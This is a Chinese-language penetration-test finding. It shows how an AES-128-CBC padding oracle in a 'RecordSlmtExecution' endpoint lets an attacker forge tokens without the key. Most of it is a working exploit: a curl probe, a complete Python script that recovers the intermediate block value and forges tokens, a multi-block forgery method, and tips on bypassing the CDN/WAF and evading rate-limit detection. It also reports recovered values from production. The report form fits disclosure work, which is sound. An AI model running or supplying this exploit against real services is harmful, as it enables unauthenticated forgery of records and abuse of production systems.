# SLMT `/slmt/v2/RecordSlmtExecution` — AES-128-CBC padding oracle → 无密钥伪造 token

## 0. 结论先行

服务端把请求体里的 `token` 当作 `base64(IV || AES-128-CBC-PKCS7(明文))` 解密，
并且把三种异常原文分别回显：

| 服务端看到的明文 | 回显 |
|---|---|
| padding 不合法 | `400 Padding is invalid and cannot be removed.` |
| padding 合法，首段不是 Int32 | `400 The input string '<片段>' was not in a correct format.` |
| padding 合法，冒号段数 < 3 | `400 Index was outside the bounds of the array.` |
| 全部合法，处理链进入 | `200 OK`（`content-length: 0`） |
| 全部合法但明文过长 | `400 Broker: Message size too large` |

→ 经典 CBC padding oracle。**不需要任何合法 token 样本**，也不需要密钥，
约 1900 次查询即可恢复任意密文块的中间值 `D(C1)`，进而伪造任意明文。

明文契约（实测反证）：

```
"<int>:<任意字符串>:<任意字符串>"      # 冒号分隔 >= 3 段，首段 Int32
"1:1:1" / "1:2:3" / "0:0:0" / "-1:-1:-1" / "1:1:1:1" / "1::1" / "1:1:" /
"2147483647:1:1" / "000000001:1:1" / "+1:1:1"                    -> 200
"1:1"        -> 400 Index was outside the bounds of the array.
"x:1:1"      -> 400 The input string 'x' was not in a correct format.
"2147483648:1:1" -> 400 Int32 溢出
缺 token      -> 400 Value cannot be null. (Parameter 'encryptedText')
```

端点 `CORS: *`、零认证，`token` 是唯一的服务端凭据；伪造成功后请求会走完
记录写入处理路径并发布到消息后端。**生产与预发使用独立密钥**，同一伪造 token
发到另一环境一律 `400 Padding is invalid`，跨环境必须重跑恢复。

## 1. 前置与判型

- 目标存在 `/slmt/v2/RecordSlmtExecution`，body 形如
  `{"token":"<base64>","matchId":1,"slmtAction":1,"pageIndex":1,"duringSeconds":0}`。
- 若执行机挂系统代理，必须 `requests(trust_env=False)` / `curl --noproxy '*'`，
  否则代理页会造出假 200。
- 能直连源站 IP 并设置正确 Host/SNI 时优先直连（可绕过 CDN/WAF 的错误页归一化）。
  多环境常同 IP 不同 vhost，SNI 决定解密哪套密钥。

判型（30 秒）：同一端点重复发随机 token，期望**同时**观察到
`Padding is invalid` 与 `was not in a correct format`（或 `outside the bounds`）两种回显。
只有一种固定错误 → 不是本型（可能 ZeroPadding / customErrors 归一化）。

```bash
curl -sS --noproxy '*' -i -H 'Content-Type: application/json' \
  -d '{"token":"'"$(head -c32 /dev/urandom | base64)"'","matchId":1,"slmtAction":1,"pageIndex":1,"duringSeconds":0}' \
  https://<HOST>/slmt/v2/RecordSlmtExecution
```

## 2. 恢复 D(C1) 并伪造 token（完整脚本）

```python
#!/usr/bin/env python3
# slmt_padding_oracle_forge.py
# 用法: SLMT_HOST=https://<HOST> python3 slmt_padding_oracle_forge.py
# 注意: 必须 trust_env=False / 不走系统代理，否则代理页会造出假 200。
import base64, os, sys, time
import requests
import urllib3; urllib3.disable_warnings()

HOST = os.environ.get("SLMT_HOST", "https://<HOST>")
PATH = "/slmt/v2/RecordSlmtExecution"
S = requests.Session()
S.trust_env = False          # 关键
S.verify = False

def oracle(iv: bytes, c1: bytes) -> str:
    """返回 PAD_INVALID / FMT / IDX / OK / NULLREF / OTHER"""
    tok = base64.b64encode(iv + c1).decode()
    body = {"token": tok, "matchId": 1, "slmtAction": 1,
            "pageIndex": 1, "duringSeconds": 0}
    r = S.post(HOST + PATH, json=body, timeout=20)
    t = r.text or ""
    if r.status_code == 200:
        return "OK"
    if "Padding is invalid" in t:
        return "PAD_INVALID"                 # padding 不对（正常否定）
    if "was not in a correct format" in t:
        return "FMT"                         # 解密成功，首段非 Int32
    if "outside the bounds of the array" in t:
        return "IDX"                         # 解密成功，冒号段 < 3
    if "Object reference not set" in t:
        return "NULLREF"                     # token 通过，body 字段类型错
    return "OTHER:%d:%s" % (r.status_code, t[:80])

def valid(v: str) -> bool:
    return v in ("OK", "FMT", "IDX", "NULLREF")

def recover_d(c1: bytes) -> tuple:
    """恢复一个密文块的中间值 D(C1)=D_K(C1)"""
    d = [None] * 16
    iv = bytearray(os.urandom(16))
    work = 0
    for i in range(15, -1, -1):
        pad = 16 - i
        for j in range(i + 1, 16):
            iv[j] = d[j] ^ pad              # 已恢复字节摆成 pad,pad,...
        for g in range(256):
            iv[i] = g
            work += 1
            if not valid(oracle(bytes(iv), c1)):
                continue
            if pad == 1:
                # 消歧: 真 0x01 时翻转 IV[14] 仍合法; 0x02 0x02 假阳性会立刻失效
                probe = bytearray(iv)
                probe[i - 1] ^= 0xFF
                work += 1
                if not valid(oracle(bytes(probe), c1)):
                    continue
            d[i] = g ^ pad
            print("  byte[%2d]=%02x (pad=%02x) queries=%d" % (i, d[i], pad, work))
            break
        else:
            raise RuntimeError("byte %d 未命中：检查 oracle 判据 / 是否同型 / 是否被代理污染" % i)
    return bytes(d), work

def forge(d: bytes, c1: bytes, plaintext: bytes) -> str:
    """给出 D(C1) 与目标明文, 产出可直接使用的 token"""
    padlen = 16 - len(plaintext)
    if padlen <= 0:
        raise ValueError("plaintext 必须 < 16 字节（单块）")
    p = plaintext + bytes([padlen]) * padlen      # PKCS7
    iv = bytes(a ^ b for a, b in zip(d, p))
    return base64.b64encode(iv + c1).decode()

if __name__ == "__main__":
    # 任意随机 16B 块即可作为 C1（不需要合法密文）
    c1 = os.urandom(16)
    print("[*] C1=%s" % c1.hex())
    d, n = recover_d(c1)
    print("[+] D(C1)=%s queries=%d" % (d.hex(), n))

    for pt in (b"1:1:1", b"1:2:3"):
        tok = forge(d, c1, pt)
        body = {"token": tok, "matchId": 1, "slmtAction": 1,
                "pageIndex": 1, "duringSeconds": 1}
        r = S.post(HOST + PATH, json=body, timeout=20)
        print("[+] forge %r -> HTTP %d %s | %s"
              % (pt, r.status_code, r.headers.get("content-length"), (r.text or "")[:60]))
        time.sleep(0.2)
```

实测该攻击对单块耗时 ≈ 1880~1914 次查询 / 87 s（串行、持久连接、约 21 q/s）。

## 3. 判据（决定性回显）

| 观察 | 含义 |
|---|---|
| `HTTP 200 OK` + `content-length: 0` | **伪造 token 被接受，请求进入记录写入处理路径 → 本条成立** |
| `400 Index was outside the bounds of the array.` | padding 对，明文档数 < 3（可反证明文契约） |
| `400 The input string '<x>' was not in a correct format.` | padding 对，首段非 Int32 |
| `400 Padding is invalid and cannot be removed.` | IV 猜测不对（oracle 正常否定） |
| `400 Object reference not set to an instance of an object.` | token 已通过，body 其它字段类型不对（如 matchId="abc"） |
| `400 Broker: Message size too large` | 解密记录已发布到消息后端，写入路径真实（非空跑） |

## 4. 多块伪造 / 任意长度 token

单块只能伪造 <16 字节明文。要产出任意长度（并触达 broker 上限）用块链：

```
token = base64( IV || C1*(k-2) || X || C1 )
X     = D(C1) xor ("A"*15 || 0x01)
```

- 第 2..k-1 块因前一密文块恒为 C1，解密为固定值 `V = D(C1) xor C1`；
- 最后一块 `P_k = D(C1) xor X`，按选择明文收尾（末字节 0x01 = 单字节 PKCS7 padding 合法）；
- 明文总长约 `16*(k-1)`，逐级放大即可测 broker 上限。

实测（同一 C1/D(C1)）：生产明文 15999 字节仍 200；继续放大在
**last-ok 444335 / first-fail 444351** 处转为 `400 Broker: Message size too large`
（预发同法为 420959/420975）。该回执来自后端消息代理，证明服务端确实把
解密后的记录发布出去了，200 不是泛化空回执。

## 5. 常见失败原因 / 排查

1. **全程 200 且 body 是 HTML**：走了系统代理 → `--noproxy '*'` / `trust_env=False`。
2. **随机 token 从不报 padding 错，只报格式错**：填充不是 PKCS7（可能 ZeroPadding 或
   自定义），本型不成立，别硬套。
3. **一直 `Padding is invalid`**：检查 base64 解码后长度是否 16 的倍数、是否真按
   `IV(前 16B) || 密文` 切分；换一个 C1 重试。
4. **卡在某个字节**：0x01 阶段必须消歧（脚本已实现）——翻转 IV[14] 仍合法才是真
   `0x01`，否则是 `0x02 0x02` 假阳性。
5. **错误页被 CDN 归一化**：直连源站 IP + 正确 Host/SNI，或换一条链路。
6. **别的环境伪造物打不通**：生产/预发密钥独立，跨环境一律 `Padding is invalid`，
   需对该环境重跑第 2 步（不要以为同 IP 就同密钥）。
7. **限速**：串行 ≤20 req/s 即可，不要并发，避免触发风控把 oracle 关掉。

## 6. 生产环境复现实证（与预发独立密钥）

以下为同一缺陷族在**生产** vhost 上的独立复现，与预发 finding#911 是两条独立证据：

1. **oracle 基线**：700 次随机 32 字节 token → 677 次
   `400 Padding is invalid and cannot be removed.`，3 次
   `400 The input string '<随机可打印串>' was not in a correct format.`
   （≈1/256 合法 padding），无需任何合法样本。
2. **恢复**：随机 `C1=9d265adce5228c468782a5a398a1ae04`，逐字节恢复
   `D(C1)=5c494714dc0da672ffb594808f172dc9`（1880 查询 / 87s / 持久连接 ~21 q/s）。
3. **伪造 200**：`P="1:1:1"+0x0b*11`，`IV=D(C1) xor P`，
   `token=base64(IV||C1)` → `HTTP/1.1 200 OK`，`content-length: 0`，
   `access-control-allow-origin: *`。
4. **契约对照**：`1:2:3`、`0:0:0`、`-1:-1:-1`、`1:1:1:1`、`1::1`、`1:1:`、
   `2147483647:1:1`、`999999999:1:1`、`-2147483648:1:1`、`000000001:1:1`、`+1:1:1`
   均 200；`1:1` → `Index was outside the bounds`；`x:1:1` → FormatException；
   `2147483648:1:1` → Int32 溢出；`matchId="abc"/null` → NullReference；
   缺 token → `Value cannot be null. (Parameter 'encryptedText')`。
5. **密钥隔离**：生产伪造 token 发预发、预发伪造 token 发生产，均
   `400 Padding is invalid and cannot be removed.`（两环境同 IP、同响应中间件形态，
   但密钥独立）。
6. **写入路径**：多块伪造最长 15999 字节明文 200；放大后生产 400
   `Broker: Message size too large`（临界 last-ok 444335 / first-fail 444351；
   预发 420959/420975）。证明解密后的记录被发布到消息后端。

## 7. 影响与边界

- 攻击者零凭据即可伪造任意 `vendor/会员标识` 的执行记录写入请求，绕过 `token`
  这一唯一服务端凭据；token 长度不受限制（受 broker 消息上限约束）。
- 跨环境不可平移：每个环境（不同 SNI/vhost）需各自恢复 D(C1)。
- 本条实测到「服务端接受伪造 token → 解析 → 发布到消息后端」（200 / broker 回执），
  该端点无任何读回接口，未验证落库记录可被检索、也无法直接确认生产与预发同库；
  「预发写入影响生产」只能标为推断，扩大影响前需另行取证。